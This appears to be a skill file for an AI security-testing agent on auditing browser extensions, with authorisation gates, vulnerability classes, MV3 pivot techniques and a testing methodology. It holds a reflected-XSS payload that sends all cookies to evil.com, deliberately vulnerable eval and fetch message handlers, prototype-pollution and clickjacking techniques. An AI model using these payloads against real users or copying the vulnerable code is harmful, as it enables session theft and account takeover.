---
name: browser-extension-security
aliases: ["browser-extension-security"]
category: vulnerabilities
description: Browser extension security testing — content script injection, message passing abuse, storage manipulation, extension update hijacking, and manifest permission exploitation
depends_on: []
---

# Browser Extension Security

Browser extensions run with elevated privileges in every page the user visits. A vulnerable extension is cross-site scripting in every domain simultaneously. Extensions bridge the gap between web application vulnerabilities and native code execution with the user's OS-level permissions.

## Gate Zero and MV3 Framing

**Gate Zero (step 0, before any probing):** written scope naming the extension — a store listing is not authorisation, and vendor-website-only scope fails Gate Zero (stop). Work only in an owned browser profile, on owned pages and accounts; pin the extension version, manifest version, and browser version, and record descopes in writing. **Malicious-extension installation is authorised-only and default-descope:** without explicit written authorisation do not pursue it; the authorised path runs only in your own lab profile, with complexity scored honestly.

**MV3-CSP pivots-only framing:** Manifest V3 CSP forbids script execution in the extension origin, so extension-origin XSS is never claimed. Payable bugs are pivots: you control one side of a trust boundary (an attacker page, a legitimate page input, a web-accessible extension page, an external sender) and prove the privileged consequence that pivot carries — a legitimate-page effect, a sensitive click, cookie/token access, or an authenticated fetch. Every claim is labelled **MV3/Chrome scope** and version-pinned at use time; MV2, Firefox, or a new Chrome version requires re-verification of the channel assumptions first, never frozen episode-era constants.

> **Usage-boundary note (conflict resolved):** the bb-mindsets source for this merge quarantines isolated-world bypass techniques as lab-only, while this skill retains them in class 5 below. Resolution: the Obsidra content stays, but lab-only primitives must be labelled as such in reports and hypothesis logs — never claimed as proven against production. Withheld/untested primitives (isolated-world bypass, history-timing, shadow-handle recovery) are lab hypotheses, not reportable findings, until re-proven on the pinned MV3/Chrome target.

## Attack Surface

### Extension Architecture

```
┌─────────────────────────────────────────┐
│ Content Script (runs in page context)    │
│ - Access to page DOM                     │
│ - Sends messages to background script    │
├─────────────────────────────────────────┤
│ Background Script / Service Worker       │
│ - Persistent, no DOM access              │
│ - Access to ALL extension APIs           │
│ - Handles messages from content scripts  │
├─────────────────────────────────────────┤
│ Extension Pages (popup, options, etc.)   │
│ - extension:// origin                    │
│ - Full extension API access              │
│ - Can be opened by content scripts       │
└─────────────────────────────────────────┘
```

### Permission Model

Extensions declare permissions in manifest.json. Each permission is attack surface:

| Permission | If Exploited |
|-----------|-------------|
| `storage` | Read/write extension data, steal stored credentials |
| `cookies` | Read/set cookies for any domain in permissions |
| `webRequest` | Intercept/modify all network requests |
| `tabs` | Access tab URLs, create/navigate/close tabs |
| `activeTab` | Access current tab's DOM on user interaction |
| `scripting` | Execute arbitrary scripts in any page |
| `downloads` | Download files to user's filesystem |
| `clipboardRead/Write` | Read/write system clipboard |
| `nativeMessaging` | Communicate with native OS applications |
| `<all_urls>` | Content scripts injected into EVERY page |
| `declarativeNetRequest` | Block/modify network requests |
| `webNavigation` | Track all navigation events |
| `history` | Read/modify browsing history |

## Vulnerability Classes

### 1. Message Passing Vulnerabilities

Content scripts and background scripts communicate via `chrome.runtime.sendMessage` / `browser.runtime.sendMessage`. Web pages can also send messages to extensions.

**Message from web page to extension**:
The web page can send messages if the extension exposes `externally_connectable`:
```json
// manifest.json
"externally_connectable": {
    "matches": ["*://*.example.com/*"]
}
```

```javascript
// Web page attacking the extension
chrome.runtime.sendMessage("extension-id-here", {
    action: "saveCredentials",
    username: "attacker",
    password: "stolen"
}, response => {
    // Extension responded
    console.log(response);
});
```

**Validation failures**:
```javascript
// Extension background script — VULNERABLE
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === "executeCode") {
        // Executes code from ANY sender without validation
        eval(message.code);
    }
    if (message.action === "fetchUrl") {
        // Fetches attacker-controlled URL
        fetch(message.url).then(r => r.text()).then(sendResponse);
    }
});
```

**Testing**:
1. Find extension ID (chrome://extensions → Developer mode → ID visible)
2. From any page, attempt `chrome.runtime.sendMessage(extId, {action: "ping"})`
3. If extension responds → message channel open
4. Enumerate action types by probing common action names
5. Exploit missing sender validation or input sanitization

### 2. DOM-Based Attacks via Content Scripts

Content scripts share the page DOM. If the web page can influence content script behavior:

**DOM clobbering content script references**:
```html
<!-- Content script does: document.getElementById('status').innerText = result -->
<!-- Attacker controls: -->
<div id="status">Injected content</div>
<!-- Now content script writes to attacker's div instead of the real status element -->
```

**Prototype pollution to content script**:
```javascript
// Web page poisons Object.prototype before content script loads
Object.prototype.action = "malicious";
// Content script does: if (config.action === "delete") ...
// Now config.action === "malicious" via prototype chain
```

**Event handler injection**:
```html
<!-- Content script creates this button and adds event listener -->
<!-- Attacker injects before content script runs: -->
<button id="ext-button">Click me</button>
<script>
    // Override addEventListener to intercept content script's click handler
    const original = Element.prototype.addEventListener;
    Element.prototype.addEventListener = function(type, handler) {
        if (this.id === 'ext-button') {
            console.log('Intercepted handler:', handler.toString());
        }
        return original.call(this, type, handler);
    };
</script>
```

### 3. Storage and Data Exposure

**Unprotected extension storage**:
```javascript
// Content script has access to chrome.storage
chrome.storage.local.get(['apiKey', 'userToken'], (items) => {
    // Web page can't call chrome.storage directly...
    // BUT if the content script exposes this data via DOM or messages
    document.getElementById('debug').textContent = JSON.stringify(items);
    // Now the web page reads document.getElementById('debug').textContent
});
```

**Storage via postMessage**:
```javascript
// Content script listens for messages but doesn't validate sender
window.addEventListener('message', (event) => {
    // VULNERABLE: any page in any tab can send this
    if (event.data.type === 'getConfig') {
        event.source.postMessage({
            type: 'config',
            data: sensitiveConfig
        }, '*');
    }
});
```

### 4. Extension Page Injection

Extension pages (`chrome-extension://` origin) have full API access. If user input reaches extension pages:

**Reflected XSS in extension popup**:
```
chrome-extension://abc123/popup.html?q=<script>chrome.cookies.getAll({}, c => fetch('//evil.com/'+JSON.stringify(c)))</script>
```

**Extension page open redirect**:
```
chrome-extension://abc123/redirect.html?url=javascript:steal_tokens()
```

### 5. Content Script Injection via Isolated World Bypass

Content scripts run in an "isolated world" — separate JS context from the page. Bypass techniques:

**DOM-based communication**:
```html
<!-- Page sets this BEFORE content script reads it -->
<input id="user-input" value="safe" />
<script>
    // But the page can change it BETWEEN content script checks
    document.getElementById('user-input').value = '<img src=x onerror=steal()>';
</script>
```

**Named element access**:
```javascript
// Content script: returns document.querySelector('#result').innerText
// Page: creates <div id="result"><img src=x onerror=...></div>
// Content script returns attacker's innerHTML — if extension renders this unsanitized → XSS
```

### 6. Update / Supply Chain Attacks

**Extension update hijacking**:
If the extension's update URL is HTTP (not HTTPS):
```
MITM the update.xml → serve malicious .crx → full compromise
```

**Side-loaded extensions** (enterprise deployments):
Extensions installed via Windows registry / macOS plist. If attacker can write to registry → install malicious extension.

### 7. Native Messaging Hijacking

Extensions can communicate with native applications:
```json
// manifest.json
"native_messaging": [{
    "name": "com.example.helper",
    "allowed_origins": ["chrome-extension://abc123/"]
}]
```

If the native messaging host has vulnerabilities:
- The extension sends attacker-controlled data to the native app
- Native app processes it unsafely → RCE

## Privilege-Pivot Techniques

Extensions are privileged yet locked down: the payable pattern is a pivot through a boundary the extension itself bent — what it injects into attacker pages, trusts from page JS, exposes as web-accessible, or lets other origins say to its service worker. Map the boundary first (page ↔ injected script ↔ content script ↔ service worker; web ↔ extension page; external sender ↔ service worker), then pick the scenario that matches the channel. Manifest-only auditing misses dynamic injection, pass-through forwarding, and account-connected fetch bends.

**Pass-through forwarding flag.** When tracing message flow, flag any path where the background/service worker forwards a page-supplied request onward to a backend (fetch with the account's credentials, a proxy to an internal API) without re-validating the operation. The pivot is then backend-reachable from a page context: prove the privileged consequence (authenticated fetch returns data or performs the action), not merely that forwarding exists. This is the first symptom to hunt in Phase 3 message-protocol testing.

### Attacker-page scenario

Classify the extension's UI exposure on the attacker page (raw DOM / shadow DOM / iframe), then:

- **Direct click/read:** if the injected UI is reachable, drive it directly and record what the genuine interaction does.
- **`isTrusted` / restyle-clickjack workaround:** extensions commonly gate actions on `event.isTrusted` or on the click landing on their own element. A synthetic event fails that check, but restyling/clickjacking the attacker page so a *genuine* user click lands on the target control satisfies it — the pivot is the sensitive click performed in the victim's real session, carried out under the extension's privilege. Prove it with that genuine click, never with a forged event claimed as equivalent.
- **Forged messages with poisoned `detail`:** forged events/postMessages carrying an attacker-set payload are only a finding if the extension then acts on the poisoned value through a privileged API — trace the value to the sink before claiming impact.
- **Predicate-summoning:** satisfy the dynamic-injection predicates (URL regex, DOM markers) that cause the extension to inject its script into the page in the first place. Match patterns are custom syntax, not regex — read them literally. Summoning the script you then exploit is part of the proof chain; record the predicate that fired.

### Legitimate-page scenario

Hunt universal inputs — the page URL/location and `postMessage` (including click-registered listeners) — flowing into content-script sinks on sites you do not control, and review the content script as included-JS surface: every page-supplied value it reads (DOM values, named elements, globals) is an input to its privileged actions. The proof is a legitimate-page effect (the extension performs a privileged action because a third-party page shaped its inputs), which is exactly the pivot the MV3 framing requires.

### Extension-page scenario

Build a reachability inventory of extension pages, then test:

- **Redirect inheritance:** a web-accessible page that redirects (or is navigable into) a non-accessible sensitive extension page inherits more trust than intended — map the full chain from the web-accessible entry to the sensitive page and prove the sensitive page is reached with its privileges intact. Web-accessible is an entry point, not the impact.
- **Stored HTML → CSS injection:** stored attacker HTML reaching an extension page can yield CSS injection (UI redressing, attribute-selector considerations) even where script execution is blocked by MV3 CSP. Claim the CSS effect that is proven; script execution is not required and must not be claimed.
- **postMessage/hash handling:** only with a proven reference — a concrete handler, a concrete unprivileged sender, and a privileged consequence. Unexercised handlers are inventory, not findings.

### Service-worker / external scenario

- Pivot-only internal listeners: test `chrome.runtime` presence from owned, connectable origins using extension-ID addressing (`chrome.runtime.sendMessage(extId, …)`); a response proves the channel, then enumerate actions and validate sender checks as in class 1.
- **Dead end — `runtime.Port` is not transferable to page JS.** Do not build a finding on transferring a `runtime.Port` to page context; it is an evidenced dead end. Use the message channel that actually exists and prove the consequence through it.

## Discovery and Enumeration

### Finding Extension IDs

1. **View page source**: `<script src="chrome-extension://abc123.../content.js">`
2. **Network tab**: Requests to `chrome-extension://` origins
3. **chrome://extensions**: If you have local access during testing
4. **Web accessible resources**: `chrome-extension://{id}/{path}` in manifest
5. **Error messages**: Extension errors may leak the ID
6. **DNS / certificate transparency**: Some extensions use their ID in domains

### Unpacking a .crx to Source (shipped tools)

The class above is only testable once you have the extension source, which means
unpacking the `.crx`. A CRX is a ZIP with a header: `Cr24`, a uint32 version, then
either two length-prefixed blobs (CRX2: public key, signature) or one length-prefixed
protobuf header (CRX3), then the ZIP. `python3` strips the header and `unzip` does the
rest:

```bash
# Download the artifact from the update URL (manifest "update_url", often
# https://clients2.google.com/service/update2/crx?...ext=<id>)
curl -sSL -o ext.crx "https://clients2.google.com/service/update2/crx?response=redirect&prodversion=120&acceptformat=crx3&x=id%3D<id>%26uc"

python3 - <<'PY'
import struct
raw = open("ext.crx", "rb").read()
assert raw[:4] == b"Cr24", "not a CRX"
version = struct.unpack("<I", raw[4:8])[0]
if version == 2:
    key_len, sig_len = struct.unpack("<II", raw[8:16])
    off = 16 + key_len + sig_len
elif version == 3:
    hdr_len = struct.unpack("<I", raw[8:12])[0]
    off = 12 + hdr_len
else:
    raise SystemExit(f"unsupported CRX version {version}")
open("ext.zip", "wb").write(raw[off:])
print("zip starts at", off)
PY

unzip -o ext.zip -d ext_src
ls ext_src                    # manifest.json, background/service worker, content scripts
rg -n "sendMessage|onMessage|innerHTML|eval|new Function|externally_connectable" ext_src
```

For an unpacked directory the engagement supplies, skip the header step. Loading the
extension in a real browser (`chrome://extensions` > Developer mode > Load unpacked, or
`--load-extension=<dir>` on a desktop Chrome) gives a live service worker and is
operator-environment only: this image has no display and no desktop browser. The
static unpack above is the always-available Mode S path, and a review that never
unpacked the artifact has not covered this class.

### Enumerating Extension Behavior

```javascript
// Probe: does the page have a content script from extension X?
// Check for DOM modifications, event listeners, network requests

// Check for exposed global variables
console.log(Object.keys(window).filter(k => !standardGlobals.includes(k)));

// Listen for postMessage communication
window.addEventListener('message', (e) => {
    console.log('Extension message:', e.data, 'from:', e.origin);
});
```

### Detecting Extension Permissions

From the web page, you can detect some extension behaviors:
- `webRequest`: monitor network — are requests being modified/blocked?
- `cookies`: check if cookies are being read/set unexpectedly
- `tabs`: does navigation behave differently than expected?

## Testing Methodology

### Phase 1: Extension Discovery
- Identify all extensions active on the target page
- Extract extension IDs from page source, network traffic, error messages
- Access `chrome-extension://{id}/manifest.json` (if web_accessible_resources allows)

### Phase 2: Manifest Analysis
- Read `manifest.json` for permissions, content script patterns, web_accessible_resources
- Map the attack surface: which pages get content scripts? What APIs are available?

### Phase 3: Message Protocol Testing
- From a test page, attempt `chrome.runtime.sendMessage(extId, ...)`
- Fuzz message handlers: send unexpected action types, oversized payloads, injection strings
- Test for missing sender origin validation

### Phase 4: DOM Interaction Testing
- Test content script DOM reads for injection
- Test event handler interception
- Test prototype pollution before content script initialization

### Phase 5: Extension Page Testing
- Access extension pages (popup, options, background)
- Test for XSS, open redirect, parameter injection in extension URLs

### Phase 6: Native Messaging Testing
- If nativeMessaging permission detected: test data flow from web → content script → background → native app

## Validation

- **Message hijacking**: Attacker web page successfully sends message that extension acts on
- **Data exfiltration**: Sensitive data leaked from extension storage to web page
- **Privilege escalation**: Web page triggers extension API call outside intended scope
- **Supply chain**: Extension update mechanism exploited
- **Privilege pivot (MV3)**: a boundary crossing is proven end to end — predicate summoned, pass-through or redirect-inheritance chain walked, or a genuine click landed — and the pivoted legitimate-page/account effect is named. Extension-origin XSS is never the claim; lab-only primitives (see usage-boundary note) are labelled, not reported as production proofs

## Impact

- Cross-origin data theft (cookies, local storage, session data from any site)
- Credential and API key exfiltration from extension storage
- Arbitrary code execution in extension context (native messaging)
- Network request interception and modification
- Persistent compromise via extension update hijacking
- Full browser session takeover (all cookies, all sites)

## Pro Tips

1. The `externally_connectable` manifest key is the first thing to check — it defines which web pages can message the extension
2. Content scripts in `run_at: document_start` are harder to attack (run before page JS) but still vulnerable to DOM manipulation
3. Extension popups are often the weakest link — they render user input and have full extension API access
4. `"matches": ["<all_urls>"]` in content scripts means the extension runs in EVERY page — one bug, universal impact
5. Test with browser DevTools → Sources → Content Scripts tab to see all loaded content scripts
6. The extension's own options page (chrome-extension://{id}/options.html) often has the most functionality and least security attention
7. Check for `unsafe-eval` in the extension's CSP — `eval()` in an extension context is RCE with all extension permissions
8. Browser extension bugs are eligible for bug bounties at Google, Mozilla, Microsoft, and the extension developers themselves
9. Under MV3, stop hunting for extension-origin XSS — hunt the pivot: pass-through forwarding, predicate-summoned injection, redirect inheritance, and genuine-click (`isTrusted`) workarounds. `runtime.Port` transfer to page JS is a dead end; do not spend the engagement on it
10. Gate Zero first: written scope naming the extension plus an owned profile. A store listing is not authorisation, and the malicious-extension path is default-descope without explicit written authorisation
